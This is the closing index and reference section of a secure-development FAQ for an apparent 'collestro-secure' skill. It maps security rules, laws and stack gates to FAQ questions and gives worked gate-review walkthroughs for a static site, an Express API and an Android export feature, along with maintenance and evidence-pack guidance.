Read right-to-left when a rule fires in review: the rule ID locates the contract, the question column gives the short operational answer, and 12.2 gives the law and case columns for the same question.

| Rule | One-line subject | FAQ questions |
|---|---|---|
| R-SEC-01 | Inventory entry points | Q2, Q5 |
| R-SEC-02 | Classify inputs by trust | Q1, Q28 |
| R-SEC-03 | Mark trust boundaries with controls | Q7, Q9 |
| R-SEC-04 | Map secrets and credentials | Q2, Q37 |
| R-SEC-05 | Inventory third parties per page | Q49, Q96 |
| R-SEC-06 | Actor-action matrix before routes | Q3, Q8 |
| R-SEC-07 | Insert text by default | Q10, Q11, Q98 |
| R-SEC-08 | Encode for the exact context | Q10, Q14 |
| R-SEC-09 | Safe URL schemes | Q12 |
| R-SEC-10 | Never build code from strings | Q10, Q17, Q54 |
| R-SEC-11 | Parameterize every query | Q13, Q17 |
| R-SEC-12 | Escape JSON in script blocks | Q14 |
| R-SEC-13 | Sanitize at render time | Q11, Q16 |
| R-SEC-14 | CSS, SVG, markdown as markup hazards | Q15, Q88 |
| R-SEC-15 | Neutral credential failure message | Q18, Q85 |
| R-SEC-16 | Rate-limit auth endpoints | Q19, Q86 |
| R-SEC-17 | Rotate session identifiers | Q20, Q76, Q93 |
| R-SEC-18 | Secure, HttpOnly, SameSite on cookies | Q21, Q97 |
| R-SEC-19 | Validate tokens strictly | Q22, Q79 |
| R-SEC-20 | Constant-time comparison | Q24, Q52 |
| R-SEC-21 | CSPRNG for tokens and ids | Q25, Q27 |
| R-SEC-22 | Step-up for sensitive actions | Q26, Q87 |
| R-SEC-23 | Server re-validates; client is UX | Q28, Q83 |
| R-SEC-24 | Strict schema validation | Q29, Q69, Q83 |
| R-SEC-25 | Normalize before comparing | Q30, Q83 |
| R-SEC-26 | Length and size limits first | Q31, Q36, Q88 |
| R-SEC-27 | Credential fields for humans and managers | Q32, Q94 |
| R-SEC-28 | One-time codes single-use and honest | Q33, Q85 |
| R-SEC-29 | Safe methods with CSRF protection | Q34, Q95 |
| R-SEC-30 | Idempotency for payments and destructive actions | Q35, Q95 |
| R-SEC-31 | Secrets from a manager at runtime | Q37, Q38, Q92 |
| R-SEC-32 | Rotate on schedule and on suspicion | Q39, Q82 |
| R-SEC-33 | Memory-hard KDF for passwords | Q40, Q87 |
| R-SEC-34 | Encrypt at rest, keys apart | Q45 |
| R-SEC-35 | Storage private by default | Q43, Q88 |
| R-SEC-36 | Deletion reaches every copy | Q44, Q64 |
| R-SEC-37 | Pin dependencies and lockfiles | Q46, Q47 |
| R-SEC-38 | SRI and allowlisted origins | Q47, Q49 |
| R-SEC-39 | Vet dependencies; record decisions | Q46, Q51, Q53 |
| R-SEC-40 | Scope frames, widgets, SDKs | Q48, Q53, Q90 |
| R-SEC-41 | Scan in CI; remediate in SLA | Q50, Q80, Q81 |
| R-SEC-42 | Authenticate webhooks | Q52, Q84 |
| R-SEC-43 | HTTPS everywhere with HSTS | Q55, Q59, Q61, Q91 |
| R-SEC-44 | Strict CSP without unsafe-inline | Q54, Q71, Q89 |
| R-SEC-45 | Full header baseline | Q56, Q58, Q78 |
| R-SEC-46 | CORS as server-side allowlist | Q57, Q93 |
| R-SEC-47 | Hardened production configuration | Q92 |
| R-SEC-48 | No-store for sensitive responses | Q60, Q93 |
| R-SEC-49 | Collect the minimum | Q62, Q67 |
| R-SEC-50 | Consent enforced in code | Q63, Q66, Q67 |
| R-SEC-51 | Working export and erasure | Q64 |
| R-SEC-52 | Document vendor data flows | Q42, Q65, Q96 |
| R-SEC-53 | Personal data out of URLs and storage | Q23, Q79 |
| R-SEC-54 | Pseudonymize telemetry, bound retention | Q42, Q89 |
| R-SEC-55 | Rate-limit expensive endpoints | Q19, Q68, Q69, Q86, Q93 |
| R-SEC-56 | Log security events; alert on signals | Q68, Q85, Q87 |
| R-SEC-57 | Fail closed when dependencies fail | Q70 |
| R-SEC-58 | Incident runbooks for named failures | Q73, Q82, Q98 |
| R-SEC-59 | Bound request size and query cost | Q31, Q73, Q93 |
| R-SEC-60 | Security maintenance on a calendar | Q39, Q72 |

### 12.8 Law index for the same purpose

The laws are the "why" layer ([laws/security-laws.md](../laws/security-laws.md)); this index maps each to the FAQ groups that lean on it most.

| Law | Subject | FAQ groups leaning on it |
|---|---|---|
| 1 | Least privilege | Secrets, third-party, privacy, abuse |
| 2 | Fail-safe defaults | Injection, headers, transport |
| 3 | Defense in depth | Headers, third-party, troubleshooting |
| 4 | Economy of mechanism | Gate operation, third-party |
| 5 | Complete mediation | Auth and sessions, forms, troubleshooting |
| 6 | Open design | Headers and transport |
| 7 | Separation of privilege | Auth and sessions (step-up) |
| 8 | Psychological acceptability | Forms, auth, privacy, troubleshooting |
| 9 | The client is hostile | Injection, forms, secrets |
| 10 | Secrets are liabilities | Secrets and data |
| 11 | Input validation is a contract | Forms, injection |
| 12 | Authorization is a server concern | Auth and sessions, forms, headers |
| 13 | Attack surface grows monotonically | Third-party, privacy, abuse |
| 14 | The patching clock | Third-party and supply chain |
| 15 | Security is a process | Gate operation, abuse, privacy |
| 16 | Where laws collide | Gate operation (trade-off decisions) |

### 12.9 Stack-gate crosswalk

The stack gates in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) adapt S1-S7 per stack; this crosswalk says which FAQ groups carry the fix-side answers for each.

| Gate | Stack | Fix-side groups |
|---|---|---|
| A | Express / Node API | Injection (S1), auth (S4), headers (S5), secrets (S3) |
| B | Next.js full-stack | Injection, headers, forms, third-party |
| C | Django backend | Injection, auth, forms, secrets |
| D | FastAPI backend | Injection, auth, headers, secrets |
| E | Android app | Secrets (mobile storage, Q23), transport (Q61), abuse |
| F | AI feature | Secrets, privacy, abuse -- with [../../collestro-ai.md](../../collestro-ai/SKILL.md) |
| G | Static site / frontend | Injection, headers, third-party, forms (hosted forms) |
| H | Third-party integration | Third-party (Q46-Q53), troubleshooting (Q84, Q90, Q96) |

Multi-gate deliveries merge per Q7; the crosswalk is per gate, and the S8 line stays one line.

### 12.10 Maintaining this file

This FAQ is a living layer: questions arrive from real deliveries, and answers age as platforms shift. The maintenance contract keeps it trustworthy without making it heavy.

**Where new questions come from.** A question earns a number when it has been answered more than twice in review, incident triage, or handover -- the FAQ records recurring judgment, not every curiosity. The source of record for each new question is the delivery or incident that produced it; the question cites that origin in its evidence line so future editors can trace why the answer is what it is.

**The template for a new question.** Symptom or question in one line; the short answer in the first paragraph; the mechanics (with a code block or table where the answer is a shape); the common mistakes or the cause catalog where the question is a troubleshooting one; the evidence line stating what proof closes it; and the pointer line naming the rule, law, case, or stack gate that carries the full contract. Questions that cannot fit the template do not belong here yet -- they belong in a discussion until they compress.

**The graduation rule.** When an answer's content becomes checkable -- a statement a reviewer can verify with evidence -- it graduates into [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) as a numbered rule, and the question here slims down to cite it. The FAQ keeps the operational shape; the catalog keeps the contract; duplication between them is a defect to fix on sight (the same discipline as section 1's "does not restate" rule).

**The aging scan.** Each release cycle, scan the groups whose subject moves fastest (headers, third-party, troubleshooting) for answers pinned to versions, browser behaviors, or platform defaults that changed. An answer that no longer holds is corrected in the same cycle; an answer that became platform-default behavior is rewritten to say what remains to check. The scan is on the same calendar as the rule catalog's review (R-SEC-60's cadence).

**Deprecation.** A question whose answer became "the platform does this now" is not deleted -- it is marked with its date and the platform behavior, because the next reader asking the old question needs the redirect. Deletion is for questions that were wrong, which the change log records honestly.

**Ownership.** One owner, named in the repo's ownership records, reviews the maintenance items; the owner's review is the check that the index in 12.2 still matches the body -- question ranges, rule citations, and the TOC are regenerated together as one change.

### 12.11 Where this file sits in the skill

This file is the FAQ layer of `collestro-secure`, sibling to the other layers and one link from each:

- [collestro-secure.md](../../collestro-secure/SKILL.md) -- the workflow and the Security Gate (S1-S8) that sections 2 through 10 answer questions about.
- [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) -- the sixty checkable rules; the index in 12.2 and the reverse index in 12.7 keep the two files aligned.
- [laws/security-laws.md](../laws/security-laws.md) -- the fifteen invariants and the collision chapter; 12.8 maps them to the FAQ groups.
- [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) -- the per-stack gates A-H and the marking convention; 12.9 crosswalks them.
- [checklists/20-advanced-exploit-checks.md](../checklists/20-advanced-exploit-checks.md) -- the twenty checks beyond the gates; troubleshooting questions route to their rule citations.
- [checklists/security-production-controls-part-01.md](../checklists/security-production-controls-part-01.md), [part-02](../checklists/security-production-controls-part-02.md), [part-03](../checklists/security-production-controls-part-03.md) -- operational controls (PR-048 onward) behind S4, S6, and S7 lines.
- [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) -- the twelve worked BAD/GOOD pairs; the index in 12.1 maps groups to cases.
- [references/](../references/owasp-asvs-threat-modeling.md) -- OWASP mapping, ASVS usage, STRIDE threat modeling, frontend depth, and the mobile anti-RE volume.
- [workflows/6-layer-security-playbook.md](../workflows/6-layer-security-playbook.md) -- the six-layer defense architecture.
- [sources/security-tooling-repos.md](../sources/security-tooling-repos.md) -- the scanner and tooling inventory behind the evidence packs.

Across skills, the FAQ's handover questions connect to [../../collestro-ship.md](../../collestro-ship/SKILL.md) (release and incident response), and its Android-side answers connect to [../../collestro-android.md](../../collestro-android/SKILL.md) (Gate E and mobile storage). The AI-feature gate pairs with [../../collestro-ai.md](../../collestro-ai/SKILL.md).

### 12.12 Summary

- **Ninety-eight questions, ten groups:** gate operation, injection, auth and sessions, forms and inputs, secrets and data, third-party and supply chain, headers and transport, privacy, abuse and resilience, troubleshooting.
- **Every answer carries its pointer:** the rule with the checkable contract, the law with the reason, the case with the failure in code, or the stack gate with the per-framework line.
- **The gate vocabulary is fixed:** BLOCK, WARN, NOTE; PASS, FAIL, honest N/A; the one-line S8 report with its three slots.
- **The evidence bar is re-runnable:** dumps, greps, configs, tests, and screenshots a second person can produce; assertions are not evidence.
- **Troubleshooting questions diagnose by sequence:** symptom, cause catalog, ordered fixes, and the evidence the fix must leave behind.
- **The cross-reference machinery (12.1-12.9) exists so no answer is restated twice:** FAQ for the shape, catalog for the contract, laws for the reason, cases for the failure.
- **Maintenance is on the calendar:** new questions from recurring judgments, graduation into the rule catalog when answers become checkable, and an aging scan for the fast-moving groups.

When a delivery cites "S4, R-SEC-29, law 12, see Q34", every layer of the citation is one link away from this file -- and that is the whole point of the layer.

### 12.13 Worked walkthroughs: three gate runs in miniature

Each walkthrough compresses a real handover shape to one screen: the surface, the marks that matter, the questions used, and the S8 line. They are models for the reply, not substitutes for the stack gate's full checklist.

**Walkthrough one -- a static marketing site with a hosted contact form.**

```text
Surface:    one page, one form (hosted provider), two CDN scripts, no auth, no storage.
Gates:      G only.
Marks:
  S1        PASS  - textContent everywhere; the one rich-text block renders through DOMPurify
            Evidence: grep zero innerHTML hits; sanitizer call site pinned in package.json
  S2        PASS  - both scripts pinned with SRI; sandbox="" on the (only) embed; each justified
            Evidence: script tags show integrity + crossorigin; inventory lists both CDNs
  S3        PASS  - sample data synthetic; no console of config; no storage APIs
            Evidence: grep for localStorage/sessionStorage zero hits; generator file for demo rows
  S4        PASS  - provider hosts the form; spec states server re-validation by provider
            Evidence: provider's validation doc linked in the S8 obligations
  S5        WARN  - CSP deployed but style-src allows the font vendor's stylesheet
            Evidence: header dump; disclosed below with owner
  S6        PASS  - consent banner equal-weight; no pre-checked boxes; notice matches vendors
            Evidence: screenshots of banner states; vendor list equals S2 inventory
  S7        NOTE  - 429 handling verified by probing the provider's test limit
            Evidence: one screenshot of the cooldown message
S8 line: SECURITY: Gate G passed | exceptions: S5 style-src vendor allowlist pending review
  (owner: infra, 2025-03-15) | server must still: provider form validation, provider rate limits
Questions used: Q1 (evidence), Q2 (N/A on upload lines - no upload surface), Q4 (S8 slots),
  Q46-Q49 (script pinning and justification), Q54 (CSP entry), Q63 (consent).
```

**Walkthrough two -- an Express API with cookie sessions behind a new admin route.**

```text
Surface:    REST API, cookie sessions, PostgreSQL, two admin routes added this delivery.
Gates:      A.
Marks:
  S1        PASS  - parameterized queries via the query builder; zero raw( hits
            Evidence: R-SEC-11 grep output attached
  S2        N-A   - no third-party scripts or frames in an API; inventory shows JSON only
            Evidence: R-SEC-05 inventory, zero script-class entries
  S3        PASS  - secrets from the platform env; log sample scrubbed; no PII in fixtures
            Evidence: secret manager reference list; scrubbed log line attached
  S4        FAIL->fixed - the new admin route checked role client-side only
            Evidence: replay as non-admin before the fix (403 missing), after the fix (403),
            R-SEC-06 matrix updated
  S5        PASS  - header baseline on every response incl. 404s
            Evidence: curl -sI on /api/missing showing the full baseline
  S6        N-A   - no personal-data surface touched; scope note
            Evidence: diff touches no user-data fields
  S7        PASS  - rate limiter covers the new routes; 429 message with cooldown
            Evidence: limiter config diff; one throttled probe
S8 line: SECURITY: Gate A passed | exceptions: none | server must still: rotate the session
  store quarterly, keep admin route in the R-SEC-60 review
Questions used: Q5 (scope: the delivery, not the repo), Q7 (single gate here), Q13 (SQL layers),
  Q20-Q21 (session rotation on the admin grant), Q34 (CSRF on state change), Q60 (no-store).
```

**Walkthrough three -- an Android feature that adds a biometric-protected export.**

```text
Surface:    Android app, one screen added: export personal data to a file, biometric gate.
Gates:      E (mobile) plus S6 privacy lines.
Marks:
  S1        N-A   - no HTML surface in the native screen
            Evidence: no WebView added; diff shows none
  S2        N-A   - no new third-party SDK
            Evidence: dependency diff empty
  S3        FAIL->fixed - export file first written to app-external storage
            Evidence: before/after diff - now scoped internal storage + MediaStore grant,
            file name CSPRNG (R-SEC-21)
  S4        PASS  - biometric step-up before export; BiometricPrompt on the action, not a flag
            Evidence: code path between request and export; negative test replays without
            fresh auth and fails (Q26's evidence shape)
  S5        PASS  - release build has cleartext off; network security config unchanged
            Evidence: manifest + config dump (Q61)
  S6        WARN  - export includes contact fields; retention of the local file undisclosed
            Evidence: disclosed with owner; fix lands with the next release (Q64's export contract)
  S7        PASS  - export cancellable; partial files cleaned on cancel
            Evidence: cancel path test screenshot
S8 line: SECURITY: Gate E passed | exceptions: S6 file retention wording pending
  (owner: mobile, 2025-04-01) | server must still: server-side export authorization,
  export event logging
Questions used: Q23 (secure storage on Android), Q26 (step-up), Q41 (no real data in fixtures),
  Q64 (export path discipline), Q67 (personal-data context), Q73 (cost of one user exporting).
```

**What the walkthroughs share.** The marks cite re-runnable evidence; the FAILs that were fixed are shown with their before/after; the N/A marks state the absent surface; the WARNs own a date; and every S8 line names what lives outside the delivered code. That pattern -- evidence, ownership, residual duty -- is the gate in miniature, and each FAQ question exists to make one part of it fast.

### 12.14 Known limits of this file

- **The FAQ is not the contract.** When this file and [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) disagree, the rule wins and this file is corrected; when the rule and the gate disagree, the stricter line wins per the stack gate's own rule.
- **Answers are platform-dated.** Browser behaviors (third-party cookies, autofill, mixed content), provider schemes, and framework defaults shift; the aging scan in 12.10 exists because these answers are written from the state of the platforms at authoring time. Verify current behavior before citing a version-specific claim in a deliverable.
- **No case law, no statutes.** Privacy answers (Q62-Q67) describe engineering controls, not legal advice; the compliance layer of the organization owns the regulatory mapping, and the FAQ's part is making the controls real.
- **One hundred percent coverage is not the goal.** Ninety-eight questions cover the recurring surface; the twenty exploit checks, the production controls, and the case library cover the deep and the rare. The routing table in 12.4 exists precisely so the FAQ does not pretend to be all of them.

### 12.15 The handover-minute checklist

For the last five minutes before pressing send -- the gate ran, the marks are in, the report is written. This is the order things get forgotten.

- [ ] Every BLOCK line is fixed, and the fix has evidence (Q1), not an intention.
- [ ] Every WARN left open has an owner and a date in the exceptions slot (Q4, Q6).
- [ ] Every N/A passed the honest test and still has its evidence line (Q2).
- [ ] The stack gate that applies was actually the one run -- multi-gate deliveries ran each (Q7).
- [ ] The S8 line is one line, three slots, and matches the reply's stated exceptions (Q4).
- [ ] The "server must still" slot names each obligation with its owner, not as a link (Q9).
- [ ] Sample data is synthetic and log lines in evidence are scrubbed (Q41, Q42).
- [ ] No secret entered the diff, the evidence pack, or this reply (Q37, Q82).
- [ ] Fixed-in-this-diff findings carry their before/after evidence where it is cheap to attach.
- [ ] The reply's first line states any disclosed exception before the reader finds it in the report.

The checklist is short because the gate already ran; it exists for the two failures that slip through working gates: the evidence that was never attached, and the obligation that was named to nobody.

### 12.16 The ten most common questions, in one line each

- **"Does the client's validation count?"** As UX only; the server re-validates and authorizes (Q28).
- **"Can the key live in the bundle if it's obfuscated?"** No; the bundle is public (Q38).
- **"Isn't SameSite enough for CSRF?"** No; keep the token, SameSite is a layer (Q21, Q34).
- **"The scanner says critical -- do we panic?"** Triage by reachability, then fix inside the SLA (Q50, Q80).
- **"Is the finding real if we cannot reproduce it?"** Verify with the discipline, then record one of three outcomes (Q98).
- **"Can we skip the gate for a small change?"** If it touches a trust boundary, no (Q5).
- **"Where do JWTs go?"** HttpOnly cookies or memory, never localStorage; short-lived with rotating refresh (Q23, Q79).
- **"N/A because the backend does it?"** Only if the surface truly does not exist here; otherwise it is an obligation to name (Q2, Q9).
- **"CORS error -- do we set the wildcard?"** Never with credentials; echo the allowlisted origin exactly (Q57, Q75).
- **"Who owns the leftover risk?"** Whoever the exceptions slot names, with the date (Q4, Q6).

The full answers are the numbered questions; this section is the pocket version for the standup where someone asks whether the client's validation is enough and the meeting needs to move on.

### 12.17 Frequently confused pairs

Ten pairs that review threads untangle weekly. Each is one sentence of separation plus the questions that carry the full versions.

- **Authentication vs. authorization.** Authentication answers "who is this"; authorization answers "may this identity do this" -- and only the server can answer the second (Q26, Q28; law 12).
- **Encoding vs. sanitization.** Encoding keeps data inert in one context (HTML entities, URL encoding); sanitization removes dangerous constructs from markup -- they compose, and neither substitutes for the other (Q11, Q16).
- **Hashing vs. encryption.** Hashing is one-way verification (passwords, Q40); encryption is reversible with the key (data at rest, Q45) -- hashing a password "so we can decrypt it" is a design smell, not a backup plan.
- **CSRF vs. XSS.** CSRF makes the browser send requests the user did not intend (tokens, SameSite, Q34); XSS runs the attacker's script in your origin (encoding, sanitization, CSP, Q10-Q11) -- and XSS typically defeats CSRF defenses, which is why S1 is BLOCK territory.
- **Secret vs. configuration.** A secret's disclosure enables an attack on its own; configuration's disclosure only informs one -- the test decides where a value lives (Q37).
- **N/A vs. exception.** N/A claims the surface does not exist (Q2); an exception admits the surface exists and the control is pending, owned, dated (Q6).
- **Rate limiting vs. lockout.** Rate limiting slows attempts with recovery; lockout denies access, which the attacker can weaponize against the user (Q19).
- **Pinning vs. allowlisting.** Pinning binds content to exact bytes (scripts with SRI, Q47); allowlisting admits a set of origins or schemes (CSP script-src, URL schemes, Q12, Q54) -- pinning is allowlisting with bytes.
- **Preflight vs. simple request.** A preflight is the browser's OPTIONS question before a non-simple request (custom headers, JSON content type); a simple request goes straight through -- debugging CORS differs per leg (Q57, Q75).
- **HSTS vs. certificate pinning.** HSTS forces the scheme (http never happens); pinning binds the certificate identity (this key, and only this key) -- different layers, both optional, each with rotation consequences (Q55, Q91).

The pairs matter because arguments that stall reviews are usually two correct statements about two different layers; naming the pair resolves them faster than picking a side.

### 12.18 Where the ninety-eight questions came from

The question set is not a syllabus; it is a harvest. Each group below records what it was harvested from, so future maintainers know what kind of material each group absorbs and what should be routed elsewhere instead.

| Group | Harvested from | What it does NOT absorb |
|---|---|---|
| Gate operation (Q1-Q9) | Delivery threads where marks, scope, or the report line were disputed | The marking mechanics themselves (stack gate, section 3) |
| Injection (Q10-Q17) | Review comments on sinks; exploit-check findings that were S1-class | Full sink catalogs (rule catalog, R-SEC-07 to R-SEC-14) |
| Auth and sessions (Q18-Q27) | Login and session incidents; handover questions about tokens and storage | Password-reset UI flows (design skill, [../../collestro-design.md](../../collestro-design/SKILL.md)) |
| Forms and inputs (Q28-Q36) | Form delivery reviews; the too-strict and too-loose validation debates | Accessibility of forms (design and review skills) |
| Secrets and data (Q37-Q45) | Scanner findings; incident post-mortems on exposure and rotation | Infrastructure key management beyond the app (ship skill) |
| Third-party (Q46-Q53) | Integration PRs; supply-chain alerts and their triage threads | Vendor contract negotiation (ownership outside engineering) |
| Headers and transport (Q54-Q61) | Deployment reviews; the "works locally" class of production failures | Edge/CDN product configuration (platform teams' own docs) |
| Privacy (Q62-Q67) | Feature reviews touching personal data; consent implementations | Regulatory interpretation (compliance owns it; FAQ states controls) |
| Abuse and resilience (Q68-Q73) | Post-launch abuse incidents; resilience findings in review | Capacity planning (ship skill's reliability materials) |
| Troubleshooting (Q74-Q98) | Production breakages that followed hardening; on-call threads | Incident command process (ship skill; the FAQ stops at the fix) |

**The routing discipline in one paragraph.** A question that keeps recurring *inside engineering* belongs here; a question that keeps recurring *between engineering and another function* belongs in the interface between the skills (this file names those interfaces in Q9 and 12.11); a question that recurs *inside another function* belongs there. The harvest table exists so the FAQ does not slowly annex every discussion it once hosted -- its job is the engineering-side short answer with a pointer outward.

**Answer provenance.** Answers were written from the same training knowledge base as the rest of the skill's merged materials: mechanisms that are stable (injection classes, session discipline, secret handling) are stated as durable; mechanisms that are platform-dependent (cookie handling, browser autofill, third-party cookie policy, vendor signature schemes) are written with their dependency named, per 12.14's limits. Where a question would tempt a version-specific claim -- the CSP report endpoint's behavior, a vendor's exact header names -- the answer states the shape and points at the vendor's current documentation rather than restating a version.

**The provenance test for new questions.** Before a question earns a number: has it recurred (twice is the bar), can it be answered in the FAQ's depth without duplicating a rule, does its answer stay true when the framework version changes, and does it name its evidence? A question failing any of the four goes to the backlog of section 12.10's maintenance list instead of the numbered sequence -- the sequence's value is that every entry passed the same bar, and the reader's trust depends on the bar staying high.

This file ends where the layers below it begin: the gate says what to check, the rules say what must be true, the laws say why, the cases say what failure looks like -- and this file says what everyone actually asks on the way through.

### 12.19 Answer index by evidence type

The gate's marks ride on evidence; this index groups the questions by the artifact that satisfies them, so the evidence pack for a delivery can be assembled from the marks instead of from memory.

| Evidence artifact | Satisfies the marks of | Produced by |
|---|---|---|
| `curl -sI` header dumps | Q54-Q61, Q78, Q97 | One command per public hostname, scripted in CI |
| Zero-hit greps | Q10-Q17, Q38, Q72 | The S1/S3 grep list from the rule catalog's verification methods |
| Configuration files (CSP, limiter, CORS, cookies) | Q19-Q21, Q54, Q57, Q60, Q86, Q93 | The config diff attached to the delivery |
| Test runs with hostile payloads | Q10-Q17, Q69, Q88, Q98 | The payload file reused in the test suite |
| Dependency scan / audit output | Q46, Q50, Q80-Q81 | The CI scan step's report |
| Secret-scanner run with zero findings | Q37, Q38, Q82 | Pre-commit and CI scanning ([sources/security-tooling-repos.md](../sources/security-tooling-repos.md)) |
| Scrubbed sample log lines | Q42, Q68, Q85 | One line per log class, attached in the evidence pack |
| Network traces (consent, third parties) | Q49, Q63, Q90, Q96 | Browser devtools capture before and after the control |
| Negative authorization probes | Q18, Q28, Q34, Q87, Q93 | Replay tests as a lower-privileged identity |
| Replay and idempotency tests | Q35, Q95, Q84 | Two identical requests, one execution |
| Erasure and export walkthrough | Q44, Q64 | One seeded test identity through the data map |
| Screenshots of states and messages | Q68, Q69, Q87, Q94 | The UI in each error and consent state |

**Assembling the pack.** Start from the marks the delivery produced, not from the table's full width: an API delivery needs the header dump, the greps, the configs, the probe outputs, and the scan report; a static site needs the header dump, the script inventory, and the consent trace. The pack that satisfies the marks *is* the evidence section 3.3 of the stack gate describes -- this index only names which questions consumed which artifact.

**The re-run test as the final filter.** Every artifact in the pack is re-runnable by a second person: the greps repeat, the curls repeat, the probes replay. An artifact that cannot be re-run -- "trust me, we tested it" -- is replaced by the command or the test that produced it before the pack ships. That single filter is what separates an evidence pack from a folder of assurances, and it is the habit the whole gate exists to build.

### 12.20 The file in one minute

If this file were read in ninety seconds, these are the lines that would survive:

- Security is a gate, not a lecture: map the surface, run the lines, fix the BLOCKs, state the exceptions, append the one-line report.
- Evidence over assertion: a mark travels with an artifact a second person can re-run.
- N/A is a claim about a missing surface, with its own evidence line; an exception is an owned, dated admission; they are not interchangeable (Q2, Q6).
- The client is hostile: every client check is UX, and the server re-validates, re-authorizes, and rate-limits (Q28, Q9).
- Secrets are liabilities: runtime injection, rotation on a calendar and on suspicion, nothing in bundles, logs, or sample data (Q37-Q45).
- Injection dies by construction: textContent by default, parameterized queries, scheme allowlists, render-time sanitization (Q10-Q17).
- Headers are one-line controls with real effect: CSP without unsafe-inline, HSTS, nosniff, frame-ancestors, no-store on the sensitive routes (Q54-Q61).
- Third parties are trust decisions: pinned versions, SRI where static, sandboxed frames, justified inventory, scanned trees (Q46-Q53).
- Privacy is enforced in code: minimum collection, real consent gating, working export and erasure, documented vendor flows (Q62-Q67).
- When it breaks in production, section 11 diagnoses by sequence and the fix leaves evidence behind.

Everything else in this file -- the indexes, the walkthroughs, the crosswalks, the provenance -- exists to make those ten lines checkable, navigable, and honest at handover.

### 12.21 Change log for this file

The FAQ follows the same change discipline as the rule catalog: changes are recorded, and each entry names what moved and why. The log is short by design -- a question that changes often is a question whose answer is platform-dependent, and 12.14's limits apply to it first.

| Revision | What changed | Why |
|---|---|---|
| Initial | Ninety-eight questions across ten groups, with the index and crosswalk sections | The harvest recorded in 12.18, from delivery reviews, incidents, and handover threads |
| Housekeeping | Question ranges in the TOC and section 11 heading extended as the troubleshooting group grew past its first crop | The group absorbed the recurring production-breakage class; ranges are regenerated with the body as one change |
| Citation fixes | Case-library citations corrected to the library's actual case numbering (01-12) | Provenance accuracy: a wrong case citation is worse than none, per the skill's attribution honesty standard |

**The rule the log enforces.** When a question's answer changes, the change entry names the trigger (a platform shift, a recurring dispute, an incident), and the question's evidence line is updated in the same change -- the same discipline the rule catalog states for its own edits. A change log that records edits but not reasons is decoration; this one exists so the next maintainer can distinguish "the platform changed" from "we changed our minds", because the two call for different follow-ups: the first ages the answer, the second ages the judgment.
